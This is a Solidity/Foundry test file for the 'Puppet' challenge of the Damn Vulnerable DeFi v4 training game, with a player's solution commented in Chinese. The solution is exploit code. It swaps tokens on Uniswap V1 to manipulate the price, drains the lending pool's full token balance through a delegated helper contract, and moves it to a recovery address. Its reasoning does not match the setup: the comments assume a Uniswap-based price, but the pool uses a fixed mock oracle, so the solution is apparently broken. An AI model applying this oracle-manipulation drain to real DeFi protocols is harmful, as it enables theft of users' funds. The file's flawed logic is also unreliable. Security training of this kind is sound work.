// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {PuppetPool, IDvtEthOracle} from "../../src/puppet/PuppetPool.sol";
import {IUniswapV1Exchange} from "../../src/puppet/IUniswapV1Exchange.sol";
import {IUniswapV1Factory} from "../../src/puppet/IUniswapV1Factory.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {SafeERC20} from
    "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";

contract PuppetChallenge is Test {
    address deployer = makeAddr("deployer");
    address recovery = makeAddr("recovery");
    address player;
    uint256 playerPrivateKey;
    PuppetHelper helper = new PuppetHelper();

    uint256 constant UNISWAP_INITIAL_TOKEN_RESERVE = 10e18;
    uint256 constant UNISWAP_INITIAL_ETH_RESERVE = 10e18;
    uint256 constant PLAYER_INITIAL_TOKEN_BALANCE = 1000e18;
    uint256 constant PLAYER_INITIAL_ETH_BALANCE = 25e18;
    uint256 constant POOL_INITIAL_TOKEN_BALANCE = 100_000e18;

    DamnValuableToken token;
    PuppetPool lendingPool;
    IUniswapV1Exchange uniswapV1Exchange;
    IUniswapV1Factory uniswapV1Factory;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        (player, playerPrivateKey) = makeAddrAndKey("player");

        startHoax(deployer);

        vm.deal(player, PLAYER_INITIAL_ETH_BALANCE);

        // Deploy a exchange that will be used as the factory template
        IUniswapV1Exchange uniswapV1ExchangeTemplate =
            IUniswapV1Exchange(deployCode(string.concat(vm.projectRoot(), "/builds/uniswap/UniswapV1Exchange.json")));

        // Deploy factory, initializing it with the address of the template exchange
        uniswapV1Factory = IUniswapV1Factory(deployCode("builds/uniswap/UniswapV1Factory.json"));
        uniswapV1Factory.initializeFactory(address(uniswapV1ExchangeTemplate));

        // Deploy token to be traded in Uniswap V1
        token = new DamnValuableToken();

        // Create a new exchange for the token
        uniswapV1Exchange = IUniswapV1Exchange(uniswapV1Factory.createExchange(address(token)));

        // Deploy the lending pool with an independent test oracle
        MockDvtEthOracle oracle = new MockDvtEthOracle(1e18);
        lendingPool = new PuppetPool(address(token), address(oracle));

        // Add initial token and ETH liquidity to the pool
        token.approve(address(uniswapV1Exchange), UNISWAP_INITIAL_TOKEN_RESERVE);
        uniswapV1Exchange.addLiquidity{value: UNISWAP_INITIAL_ETH_RESERVE}(
            0, // min_liquidity
            UNISWAP_INITIAL_TOKEN_RESERVE,
            block.timestamp * 2 // deadline
        );

        token.transfer(player, PLAYER_INITIAL_TOKEN_BALANCE);
        token.transfer(address(lendingPool), POOL_INITIAL_TOKEN_BALANCE);

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public {
        assertEq(player.balance, PLAYER_INITIAL_ETH_BALANCE);
        assertEq(uniswapV1Exchange.factoryAddress(), address(uniswapV1Factory));
        assertEq(uniswapV1Exchange.tokenAddress(), address(token));
        assertEq(
            uniswapV1Exchange.getTokenToEthInputPrice(1e18),
            _calculateTokenToEthInputPrice(1e18, UNISWAP_INITIAL_TOKEN_RESERVE, UNISWAP_INITIAL_ETH_RESERVE)
        );
        assertEq(lendingPool.calculateDepositRequired(1e18), 2e18);
        assertEq(lendingPool.calculateDepositRequired(POOL_INITIAL_TOKEN_BALANCE), POOL_INITIAL_TOKEN_BALANCE * 2);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_puppet() public checkSolvedByPlayer {
        // 本质上是要扰乱 uniswap上面的价格，因为_computeOraclePrice是根据uniswap的储备量来计算的
        // 并且现在我们的balance是大于市场的储备一个量级
        // token.approve(address(uniswapV1Exchange), POOL_INITIAL_TOKEN_BALANCE);
        // // 第一步就是要去uniswap扰乱
        // uint256 tempEthToken = PLAYER_INITIAL_ETH_BALANCE + uniswapV1Exchange.tokenToEthSwapInput(PLAYER_INITIAL_TOKEN_BALANCE, 1, block.timestamp * 2);
        // // 第二步就是去借贷池借贷
        
        // lendingPool.borrow{value: tempEthToken}(POOL_INITIAL_TOKEN_BALANCE, player);
        // // 最后就是把借来的token转给recovery
        // token.transfer(recovery, POOL_INITIAL_TOKEN_BALANCE);
        // PuppetHelper helper = new PuppetHelper();
        vm.signAndAttachDelegation(address(helper), playerPrivateKey);
        PuppetHelper(payable(player)).DoTheAllThing(
            address(token), address(uniswapV1Exchange), address(lendingPool), recovery, player, POOL_INITIAL_TOKEN_BALANCE
        );
        // helper.DoTheAllThing(
        //     address(token), address(uniswapV1Exchange), address(lendingPool), recovery, player, POOL_INITIAL_TOKEN_BALANCE
        // );
    }

    // Utility function to calculate Uniswap prices
    function _calculateTokenToEthInputPrice(uint256 tokensSold, uint256 tokensInReserve, uint256 etherInReserve)
        private
        pure
        returns (uint256)
    {
        return (tokensSold * 997 * etherInReserve) / (tokensInReserve * 1000 + tokensSold * 997);
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Player executed a single transaction
        assertEq(vm.getNonce(player), 1, "Player executed more than one tx");

        // All tokens of the lending pool were deposited into the recovery account
        assertEq(token.balanceOf(address(lendingPool)), 0, "Pool still has tokens");
        assertGe(token.balanceOf(recovery), POOL_INITIAL_TOKEN_BALANCE, "Not enough tokens in recovery account");
    }
}

contract MockDvtEthOracle is IDvtEthOracle {
    uint256 private immutable _priceWad;
    uint256 private immutable _updatedAt;

    constructor(uint256 priceWad) {
        _priceWad = priceWad;
        _updatedAt = block.timestamp;
    }

    function priceEthPerDvt() external view returns (uint256 priceWad, uint256 updatedAt) {
        return (_priceWad, _updatedAt);
    }
}

// helper是为了让player只执行一次交易，就可以完成
contract PuppetHelper {
    using SafeERC20 for IERC20;

    // uint256 constant PLAYER_INITIAL_TOKEN_BALANCE = 1000e18;
    // uint256 constant PLAYER_INITIAL_ETH_BALANCE = 25e18;

    function DoTheAllThing (address _token, address _uniswapV1Exchange, address _lendingPool, address _recovery, address _player, uint256 _amount) external {
        IERC20(_token).forceApprove(address(_uniswapV1Exchange), _amount);
        // 第一步就是要去uniswap扰乱
        uint256 tempEthToken = 25e18 + IUniswapV1Exchange(_uniswapV1Exchange).tokenToEthSwapInput(1000e18, 1, block.timestamp * 2);
        // 第二步就是去借贷池借贷
        PuppetPool(_lendingPool).borrow{value: tempEthToken}(_amount, _player);
        // 最后就是把借来的token转给recovery
        IERC20(_token).transfer(_recovery, _amount);
    }
    receive() external payable {}
}
